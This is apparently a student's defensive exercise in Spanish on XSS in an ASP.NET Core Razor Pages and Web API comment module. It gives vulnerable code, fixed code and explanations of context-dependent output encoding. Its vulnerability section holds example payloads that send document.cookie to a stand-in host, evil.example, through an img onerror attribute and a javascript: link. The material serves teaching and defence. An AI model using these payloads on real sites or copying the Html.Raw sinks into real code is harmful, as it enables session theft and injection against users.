# Objetivo 5 — Ejercicio de Defensa .NET: XSS en Razor Pages + Web API (Output Encoding)

## Consigna

Un módulo de comentarios de una aplicación **ASP.NET Core (Razor Pages + Web API)** tiene **tres vulnerabilidades XSS**. El atacante es un **usuario autenticado legítimo** que publica comentarios que después ven otros usuarios (incluido un administrador).

1. Identificar las tres vulnerabilidades, indicar el **tipo** de XSS (reflejado, almacenado o DOM) y escribir un **payload** de ejemplo para cada una.
2. Reescribir el código corregido aplicando:
   - Razor codifica por defecto → eliminar todo uso de `Html.Raw` con datos del usuario.
   - Si se necesita HTML enriquecido, sanitizar en el servidor con una librería (ej. `HtmlSanitizer`) usando **lista blanca** de etiquetas/atributos, nunca lista negra.
   - Los datos insertados dentro de JavaScript deben pasar por `JsonSerializer`, no por concatenación de strings.
   - Las URLs del usuario deben validarse (solo `http`/`https`) antes de usarse en un `href`.
3. Explicar por qué la codificación de salida **depende del contexto**: por qué `HtmlEncode` no alcanza dentro de un bloque `<script>` o de un atributo `href`.
4. Explicar por qué validar en la entrada (ej. rechazar el carácter `<`) **no reemplaza** codificar en la salida.
5. Bonus: agregar `HttpOnly` y `SameSite` a la cookie de sesión y explicar qué parte del impacto del XSS reduce y cuál no.

---

## Lo que me dieron (código vulnerable)

**`Comments.cshtml`**

```cshtml
@page
@model CommentsModel

<h2>Resultados para: @Html.Raw(Request.Query["q"])</h2>   @* (A) *@

@foreach (var c in Model.Comments)
{
    <div class="comment">
        <b>@c.Author</b>
        @* (B) El comentario se muestra como HTML *@
        <p>@Html.Raw(c.Body)</p>
        <a href="@c.Website">Sitio del autor</a>   @* (B') URL del usuario en un href *@
    </div>
}

<script>
    // (C) Se arma un objeto JavaScript concatenando el dato del usuario
    var currentUser = '@Model.CurrentUserName';
    initWidget(currentUser);
</script>
```

**`CommentsController.cs`** — guarda `Body` y `Website` **tal cual**, sin sanitizar ni validar.

---

## Las tres vulnerabilidades

### Vuln 1 — XSS **Reflejado** en el buscador (`@Html.Raw(Request.Query["q"])`)

El término de búsqueda viene del query string y se vuelca **crudo** en el HTML de la misma respuesta → **reflejado**. `Html.Raw` desactiva la codificación automática de Razor.

**Payload (link que se le pasa a la víctima):**
```
/Comments?q=<img src=x onerror="fetch('https://evil.example/c?'+document.cookie)">
```
o el clásico `?q=<script>alert(document.domain)</script>`.

### Vuln 2 — XSS **Almacenado** en el comentario (`@Html.Raw(c.Body)` y `href="@c.Website"`)

El cuerpo del comentario se guarda sin sanitizar y se renderiza con `Html.Raw` → **almacenado** (persiste en la base y se dispara para **cada** usuario que abre la página, incluido el admin). Hay **dos sinks** en el mismo dato almacenado:

- **(B) Body como HTML** → ejecución automática al renderizar:
  ```json
  POST /api/comments
  { "body": "<img src=x onerror=\"fetch('https://evil.example/s?'+document.cookie)\">",
    "website": "https://ejemplo.com" }
  ```
- **(B') Website en un `href`** → esquema peligroso `javascript:` (se ejecuta al hacer clic en "Sitio del autor"). Razor **sí** codifica el valor del atributo, pero codificar `<>&"'` **no** neutraliza el esquema `javascript:` (esos caracteres no aparecen en `javascript:alert(1)`):
  ```json
  POST /api/comments
  { "body": "hola", "website": "javascript:fetch('https://evil.example/s?'+document.cookie)" }
  ```

### Vuln 3 — XSS **Almacenado en contexto JavaScript** (`var currentUser = '@Model.CurrentUserName';`)

El nombre de usuario (dato atacante-controlado: me registro con un nombre malicioso) se **concatena dentro de un bloque `<script>`**. El tipo es **almacenado** (el nombre queda guardado y se refleja en el `<script>` cada vez que alguien ve la página).

El problema de fondo es de **contexto equivocado**: `@Model.CurrentUserName` pasa por el codificador **HTML** de Razor, pero el dato entra en un **contexto de string JavaScript**, donde hace falta codificación **JS/JSON**, no HTML. Con el codificador HTML por defecto, los breakouts más ingenuos quedan romos (las comillas se vuelven `&#x27;`, que dentro de `<script>` no se decodifican), pero es una **XSS latente/por confusión de contexto**:
- Si mañana alguien "arregla" el renderizado con `@Html.Raw(...)` o arma el string en código, el sink queda abierto.
- `HtmlEncode` **no** garantiza un literal JS válido: no codifica los separadores de línea JS **U+2028 / U+2029**, que rompen una cadena JS.

**Payload ilustrativo** (el que ejecuta cuando el dato llega sin codificación JS — p. ej. si el nombre se inyecta en el string sin escapar correctamente):
```
Nombre de usuario:  '-alert(document.cookie)-'
```
→ produce `var currentUser = ''-alert(document.cookie)-'';` (se evalúa `alert`). Variante para cerrar el bloque: `</script><script>alert(1)</script>`.

La corrección (`JsonSerializer` / `@Json.Serialize`) deja esto **robusto sin importar el contenido**.

---

## Código corregido

### `Comments.cshtml`

```cshtml
@page
@model CommentsModel

@* (1) Reflejado: Razor codifica por defecto. Sin Html.Raw. *@
<h2>Resultados para: @Request.Query["q"]</h2>

@foreach (var c in Model.Comments)
{
    <div class="comment">
        <b>@c.Author</b>

        @* (2) Almacenado:
           - Caso simple (recomendado): mostrar como TEXTO -> @c.Body (Razor codifica).
           - Si se requiere HTML enriquecido: c.Body YA fue sanitizado en el server
             con lista blanca; recién ahí es válido Html.Raw sobre contenido sano. *@
        <p>@c.Body</p>
        @* (si de verdad hace falta formato) <p>@Html.Raw(c.Body)</p>  // c.Body ya sanitizado *@

        @* (2') href: la URL fue validada http/https en el server; Razor ademas codifica el atributo *@
        <a href="@c.Website" rel="noopener noreferrer nofollow">Sitio del autor</a>
    </div>
}

<script>
    // (3) Contexto JS: Json.Serialize produce un literal JS seguro
    //     (System.Text.Json escapa <, >, &, comillas y no-ASCII a \uXXXX).
    var currentUser = @Json.Serialize(Model.CurrentUserName);
    initWidget(currentUser);
</script>
```

> `@Json.Serialize(...)` devuelve `IHtmlContent` ya seguro para `<script>` (no se vuelve a codificar). No usar `Html.Raw` con concatenación de comillas a mano.

### `CommentsController.cs`

```csharp
[Authorize]
[ApiController]
[Route("api/[controller]")]
public class CommentsController : ControllerBase
{
    private readonly AppDbContext _db;
    public CommentsController(AppDbContext db) => _db = db;

    [HttpPost]
    public async Task<IActionResult> Create(CommentDto dto)
    {
        // (2') Validación de URL: solo http/https (bloquea javascript:, data:, etc.)
        if (!Uri.TryCreate(dto.Website, UriKind.Absolute, out var uri) ||
            (uri.Scheme != Uri.UriSchemeHttp && uri.Scheme != Uri.UriSchemeHttps))
            return BadRequest("Website inválido: solo http/https.");

        // (2) Sanitización con LISTA BLANCA (NuGet: HtmlSanitizer) -- solo si se permite HTML enriquecido
        var sanitizer = new HtmlSanitizer();
        sanitizer.AllowedTags.Clear();
        sanitizer.AllowedTags.UnionWith(new[] { "b", "i", "em", "strong", "p", "br" });
        sanitizer.AllowedAttributes.Clear();          // sin href/src/style/on* -> sin vectores
        var safeBody = sanitizer.Sanitize(dto.Body);

        var comment = new Comment
        {
            Author  = User.Identity!.Name!,
            Body    = safeBody,       // HTML ya saneado (o guardar texto plano si no hace falta HTML)
            Website = uri.ToString()  // URL ya validada
        };
        _db.Comments.Add(comment);
        await _db.SaveChangesAsync();
        return Ok(comment.Id);
    }
}

public record CommentDto(string Body, string Website);
```

---

## 3) ¿Por qué la codificación de salida depende del contexto?

Cada lugar donde insertás un dato tiene su **propia gramática**, y por lo tanto su propia codificación segura. `HtmlEncode` fue diseñado para el **contexto de texto/atributo HTML normal** (convierte `< > & " '` en entidades). Fuera de ese contexto, no sirve o directamente no aplica:

- **Dentro de `<script>` (contexto JS string):** el navegador **no decodifica entidades HTML** dentro de un `<script>`. `HtmlEncode` no produce un literal JavaScript válido ni escapa lo que rompe una cadena JS (comillas en otro sentido, `U+2028`/`U+2029`, cierre `</script>`). Lo correcto es serializar a **JSON/JS** (`JsonSerializer`/`@Json.Serialize`), que escapa según las reglas de JavaScript.
- **Dentro de un `href` (contexto URL):** el peligro es el **esquema** (`javascript:`), no un metacarácter HTML. `href="javascript:alert(1)"` no contiene `< > & " '`, así que `HtmlEncode` lo deja intacto. Acá la defensa es **validar el esquema** (solo `http`/`https`), no codificar.

En resumen: **codificación/escape = función del contexto de salida**. El mismo dato necesita HTML-encoding en texto, JS/JSON-encoding en un script, URL-validation en un href y attribute-encoding en un atributo. Aplicar la codificación equivocada da una falsa sensación de seguridad.

## 4) ¿Por qué validar la entrada no reemplaza codificar la salida?

Rechazar en la entrada (p. ej. prohibir `<`) es una **lista negra incompleta** y mal ubicada:

- **Muchos payloads no usan `<`:** `javascript:` en un href, breakout de string JS con comillas, inyección en atributos con `on*=`, etc. Filtrar `<` no los frena.
- **La entrada no conoce el contexto de salida:** el mismo valor puede terminar en HTML, en un atributo, en un `<script>` o en una URL — cada uno con reglas distintas. Solo en el **momento de la salida** se sabe qué codificación corresponde.
- **El dato puede entrar por otros caminos** (import, otra API, migración) que saltean el filtro de entrada. La **salida** es el punto de control garantizado (choke point).
- **Rompe entradas legítimas:** nombres como `A < B`, fórmulas, markdown, etc.

La validación de entrada es **defensa en profundidad** (útil para reglas de negocio y para reducir ruido), pero la **defensa correcta contra XSS es la codificación/sanitización contextual en la salida**.

## 5) Bonus — `HttpOnly` y `SameSite` en la cookie de sesión

```csharp
// Program.cs (cookie de autenticación)
builder.Services.ConfigureApplicationCookie(options =>
{
    options.Cookie.HttpOnly     = true;                         // JS no puede leerla
    options.Cookie.SameSite     = SameSiteMode.Strict;          // o Lax
    options.Cookie.SecurePolicy = CookieSecurePolicy.Always;    // solo HTTPS
});
// (equivalente con AddSession: options.Cookie.HttpOnly/SameSite/SecurePolicy)
```

**Qué reduce:**
- **`HttpOnly`** impide que `document.cookie` lea la cookie de sesión → corta el **robo de la cookie** por XSS (el atacante no puede exfiltrar el token de sesión).

**Qué NO reduce:**
- **`HttpOnly` no detiene el XSS.** El script inyectado **igual corre en el origen de la víctima**: puede hacer peticiones autenticadas (la cookie se adjunta sola en cada `fetch` same-origin), leer el DOM, falsificar acciones en nombre del usuario, keylogging, defacement, etc. (es el patrón "no robo la cookie, la uso" que ya vimos en los labs del blog).
- **`SameSite`** mitiga **CSRF** (peticiones cross-site no llevan la cookie), pero es **casi irrelevante para XSS**: el XSS se ejecuta **en el mismo origen**, así que `SameSite` no lo limita. Reduce el impacto de CSRF, no el de XSS.

Conclusión del bonus: `HttpOnly` + `Secure` + `SameSite` son buenas prácticas y achican la superficie (sobre todo el robo de sesión y el CSRF), pero **no sustituyen** la corrección real del XSS, que es la **codificación/sanitización contextual de la salida**.

---

## Lo que deja el ejercicio

- **Razor codifica por defecto**: cada `Html.Raw` sobre dato de usuario es un sink potencial. La regla es no usarlo salvo sobre HTML ya **sanitizado** en el servidor con **lista blanca**.
- **La codificación es contextual**: HTML-encode para texto/atributo, `Json.Serialize` para `<script>`, validación de esquema para `href`. Usar la codificación del contexto equivocado = XSS.
- **Validar entrada ≠ codificar salida**: la entrada es defensa en profundidad; la salida es el control garantizado y context-aware.
- **`HttpOnly`/`SameSite`** limitan el **robo de sesión** y el **CSRF**, pero **no** el abuso en-sesión que permite un XSS activo. La defensa primaria sigue siendo eliminar el XSS en la salida.
